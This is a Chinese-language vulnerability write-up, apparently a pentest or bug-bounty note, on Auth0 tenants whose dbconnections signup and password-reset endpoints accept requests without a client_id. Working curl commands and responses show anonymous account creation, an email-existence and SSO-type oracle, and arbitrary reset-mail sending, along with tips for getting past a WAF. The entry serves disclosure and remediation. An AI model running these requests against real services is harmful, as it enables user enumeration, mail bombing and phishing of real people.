# Auth0 租户 dbconnections 接口缺失 client_id 校验

## 结论
`POST /dbconnections/signup`、`POST /dbconnections/change_password` 在 body **不带 `client_id`** 时仍正常执行。
属租户级接口校验缺口（auth-bypass），可匿名批量建号、对任意邮箱发重置邮件、并作为邮箱存在性/SSO 类型预言机。
因缺 client_id 无法换取 token，且 dev 库与生产独立，故本手法本身通常只到「鉴权缺口 + 用户枚举 + 写库/发信副作用」。

## 指纹
- `/.well-known/openid-configuration` 的 `issuer` 为 `https://<TENANT>.us.auth0.com/`
- 数据库 connection 名（常见 `Username-Password-Authentication`）
- 错误体风格：`{"name":"InternalExtensibilityError","statusCode":400,"code":"extensibility_error","message":"duplicate_account","friendly_message":"...","description":"duplicate_account"}`
- 无效 client_id：`{"name":"NotFoundError","statusCode":404}`

## 复现

### 1. 匿名建号（无 client_id）
```bash
curl -sS -i --noproxy '*' -X POST 'https://dev.login.<TARGET>/dbconnections/signup' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://www.<TARGET>' \
  -d '{"email":"probe<rand>@example.com","password":"<STRONG_RANDOM_PW>","connection":"Username-Password-Authentication"}'
```
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"email":"probe<rand>@example.com","email_verified":false,"_id":"<24hex>",
 "app_metadata":{},"user_metadata":{}}
```
`_id` 是租户用户库内部主键，说明记录已真实创建。

### 2. 邮箱存在性 + SSO 类型预言机
```bash
curl -sS -i --noproxy '*' -X POST 'https://dev.login.<TARGET>/dbconnections/signup' \
  -H 'Content-Type: application/json' \
  -d '{"email":"known.user@example.com","password":"<STRONG_RANDOM_PW>","connection":"Username-Password-Authentication"}'
```
```http
HTTP/1.1 400 Bad Request

{"name":"InternalExtensibilityError","statusCode":400,"code":"extensibility_error",
 "message":"duplicate_account",
 "friendly_message":"You have already signed up ... using Google Single Sign-On.",
 "description":"duplicate_account"}
```
- `duplicate_account` + friendly_message 提到 Google → 该邮箱存在且走 Google SSO
- `duplicate_account` 但提示密码账号 → 存在且为 Database 账号
- 200 + `_id` → 之前不存在（注意：此发已建号，同一邮箱不可重复探测）

> 探测量控制：每个候选邮箱只会返回一次「不存在」，之后即变 duplicate。批量枚举时对「空闲」邮箱要记账，避免自我污染。

### 3. 任意邮箱触发重置邮件
```bash
curl -sS -i --noproxy '*' -X POST 'https://dev.login.<TARGET>/dbconnections/change_password' \
  -H 'Content-Type: application/json' \
  -d '{"email":"known.user@example.com","connection":"Username-Password-Authentication"}'
```
```http
HTTP/1.1 200 OK

We've just sent you an email to reset your password.
```
无频率限制 → 邮件轰炸 / 钓鱼诱导（发信主体是该产品官方 Auth0 域，可信度高）。

### 4. 负控：证明是「缺 client_id 才放行」
```bash
curl -sS -i --noproxy '*' -X POST 'https://dev.login.<TARGET>/dbconnections/signup' \
  -H 'Content-Type: application/json' \
  -d '{"client_id":"<NONEXISTENT_CLIENT_ID>","email":"x@example.com","password":"<STRONG_RANDOM_PW>","connection":"Username-Password-Authentication"}'
```
```http
HTTP/1.1 404 Not Found

{"name":"NotFoundError","statusCode":404}
```
带一个不存在的 client_id 反而被拒 → 说明 200 的分支是校验缺失，不是 Auth0 的默认行为。

### 5. 能走多远 / 边界
```bash
# 无 client_id 换 token
curl -sS -i --noproxy '*' -X POST 'https://dev.login.<TARGET>/oauth/token' \
  -H 'Content-Type: application/json' \
  -d '{"grant_type":"password","username":"probe<rand>@example.com","password":"<STRONG_RANDOM_PW>","connection":"Username-Password-Authentication"}'
```
```http
HTTP/1.1 401 Unauthorized

{"error":"access_denied","error_description":"Unauthorized"}
```
要拿 id_token/access_token 必须带租户真实 client_id（公开的 SPA client_id 通常能在登录页 JS 中找到），此时反而会触发正常的 client 校验。

**dev / prod 用户库隔离核对**：同一新邮箱分别打 dev 域与生产域的 signup（各带正确 client_id），比较返回的 `_id`：
- `_id` 不同 → 两套用户库独立
- 结论写法：dev 侧的建号/枚举 **不能**直接推出生产 email/phone 泄漏

## 失败/误判排查
| 现象 | 原因 |
|---|---|
| 400 `invalid_request` / connection not found | connection 名写错，从 /u/login 页面或 JS 里取实际名 |
| 403 / Cloudflare 挑战页 | WAF 拦截，降速/换出口，保留 `Origin` 与浏览器 UA |
| 200 但 body 是 HTML | 打到了 SPA 回落（自定义域未绑定 Auth0 API），改用 `<TENANT>.us.auth0.com` 直连 |
| 带 client_id 也 200 | 该 client 属于这个租户，说明未复现「缺校验」分支，换一个不存在的 id 做负控 |
| 报告被判"无影响" | 明确区分：缺口本身（匿名写库+发信+枚举）与 未取得 token/未读生产 PII 是两件事，不要混写 |

## 修复方向
- 在 Auth0 租户/自定义 API 层强制 `client_id` 存在且属于本租户，缺失直接 400；
- 对 `/dbconnections/signup`、`/dbconnections/change_password` 加限速与 CAPTCHA；
- 关闭 signup 或改用 invitation-only；重置邮件响应统一为同一文案，避免存在性差异。

## 注意
- 本条目所有域名/邮箱/口令均为占位符，实测时替换为目标 Auth0 域与自控邮箱。
- 建号与发信是真实副作用，测试量最小化，切勿对真实用户批量投递重置邮件。